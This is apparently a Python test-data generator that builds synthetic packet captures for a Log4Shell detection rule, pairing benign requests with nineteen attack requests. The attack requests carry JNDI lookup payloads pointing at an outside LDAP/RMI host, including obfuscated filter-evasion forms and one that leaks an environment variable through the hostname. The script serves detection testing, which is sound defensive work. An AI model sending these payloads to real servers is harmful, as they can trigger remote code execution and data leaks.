#!/usr/bin/env python3
"""Crafted (synthetic) HTTP traces for rule 230 (Log4Shell JNDI lookup).

cyberlab was unavailable (Docker daemon not reachable), so these traces are
CRAFTED, not lab captures: field values are real, timing/framing are not.
Usage: gen.py <attack.pcap> <benign.pcap>
One TCP flow per variant, port 80, one HTTP request per flow, then a 200 reply.
"""
import base64, sys
from scapy.all import Ether, IP, TCP, Raw, wrpcap

C, S = "10.0.0.1", "10.0.0.2"
Ec = Ether(src="02:00:00:00:00:01", dst="02:00:00:00:00:02")
Es = Ether(src="02:00:00:00:00:02", dst="02:00:00:00:00:01")
J = "ldap://203.0.113.9:1389/Exploit"

def flow(sport, payload, dport=80):
    resp = b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nContent-Type: text/plain\r\n\r\nok"
    n, r = len(payload), len(resp)
    return [
        Ec/IP(src=C, dst=S)/TCP(sport=sport, dport=dport, flags="S", seq=100),
        Es/IP(src=S, dst=C)/TCP(sport=dport, dport=sport, flags="SA", seq=500, ack=101),
        Ec/IP(src=C, dst=S)/TCP(sport=sport, dport=dport, flags="A", seq=101, ack=501),
        Ec/IP(src=C, dst=S)/TCP(sport=sport, dport=dport, flags="PA", seq=101, ack=501)/Raw(payload),
        Es/IP(src=S, dst=C)/TCP(sport=dport, dport=sport, flags="A", seq=501, ack=101+n),
        Es/IP(src=S, dst=C)/TCP(sport=dport, dport=sport, flags="PA", seq=501, ack=101+n)/Raw(resp),
        Ec/IP(src=C, dst=S)/TCP(sport=sport, dport=dport, flags="A", seq=101+n, ack=501+r),
    ]

def get(uri="/", headers=None, method="GET", body=b""):
    h = {"Host": "victim.example", "User-Agent": "curl/7.68.0", "Accept": "*/*"}
    h.update(headers or {})
    if body:
        h["Content-Length"] = str(len(body))
    s = "%s %s HTTP/1.1\r\n" % (method, uri) + "".join("%s: %s\r\n" % kv for kv in h.items()) + "\r\n"
    return s.encode() + body

attacks = {
 "plain_uri":        get("/?x=${jndi:%s}" % J),
 "plain_ua":         get("/", {"User-Agent": "${jndi:%s}" % J}),
 "xff_header":       get("/", {"X-Forwarded-For": "${jndi:%s}" % J}),
 "x_api_version":    get("/", {"X-Api-Version": "${jndi:ldap://203.0.113.9:1389/a}"}),
 "referer":          get("/", {"Referer": "http://a/${jndi:rmi://203.0.113.9:1099/a}"}),
 "cookie":           get("/", {"Cookie": "sid=1; t=${jndi:dns://203.0.113.9/a}"}),
 "post_body":        get("/login", {"Content-Type": "application/x-www-form-urlencoded"}, "POST", b"user=${jndi:ldaps://203.0.113.9:636/a}&pw=x"),
 "pct_uri":          get("/?q=%24%7Bjndi:rmi://203.0.113.9:1099/a%7D"),
 "pct_all_uri":      get("/?q=%24%7Bjndi%3Aldap%3A%2F%2F203.0.113.9%3A1389%2Fa%7D"),
 "upper_case":       get("/", {"User-Agent": "${JNDI:LDAP://203.0.113.9/a}"}),
 "env_default":      get("/", {"User-Agent": "${${env:BARFOO:-j}ndi${env:BARFOO:-:}${env:BARFOO:-l}dap${env:BARFOO:-:}//203.0.113.9/a}"}),
 "lower_upper":      get("/", {"User-Agent": "${${lower:j}${upper:n}${lower:d}${upper:i}:${lower:l}d${lower:a}p://203.0.113.9/a}"}),
 "colon_default":    get("/", {"User-Agent": "${${::-j}${::-n}${::-d}${::-i}:${::-r}${::-m}${::-i}://203.0.113.9/a}"}),
 "nested_lower":     get("/", {"User-Agent": "${${lower:${lower:jndi}}:${lower:ldap}://203.0.113.9/a}"}),
 "many_colons":      get("/", {"User-Agent": "${${::::::::::::::-j}ndi:ldap://203.0.113.9/a}"}),
 "unknown_lookup_in_host": get("/", {"User-Agent": "${jndi:ldap://${env:USER}.203.0.113.9/a}"}),
 "unterminated":     get("/", {"User-Agent": "${jndi:ldap://203.0.113.9/a"}),
 "basic_auth_b64":   get("/", {"Authorization": "Basic " + base64.b64encode(b"log4shell:${jndi:%s}" % J.encode()).decode()}),
 "basic_auth_obf":   get("/", {"Authorization": "Basic " + base64.b64encode(b"u:${${::-j}ndi:rmi://203.0.113.9/a}").decode()}),
}

benign = {
 "plain_get":        get("/index.html"),
 "template_text":    get("/?tpl=${user}&name=${name:-guest}"),
 "env_default_only": get("/", {"User-Agent": "Mozilla/5.0 ${env:HOME:-x}"}),
 "jndi_no_dollar":   get("/docs?q=jndi:ldap://example.org/a"),
 "dollar_price":     get("/shop?price=$5&cur=%24"),
 "jndi_word_only":   get("/?q=${jndi}"),
 "other_lookup":     get("/", {"User-Agent": "x ${java:version} ${sys:os.name}"}),
 "jndi_bad_scheme":  get("/?q=${jndi:foo://x/a}"),
 "basic_auth_plain": get("/", {"Authorization": "Basic " + base64.b64encode(b"alice:s3cret").decode()}),
 "post_json":        get("/api", {"Content-Type": "application/json"}, "POST", b'{"a":"b","c":["${"]}'),
}

def write(path, table, base):
    pk = []
    for i, (name, payload) in enumerate(table.items()):
        pk += flow(base + i, payload)
    wrpcap(path, pk)
    print("%s: %d flows, %d packets" % (path, len(table), len(pk)))

write(sys.argv[1], attacks, 40000)
write(sys.argv[2], benign, 41000)
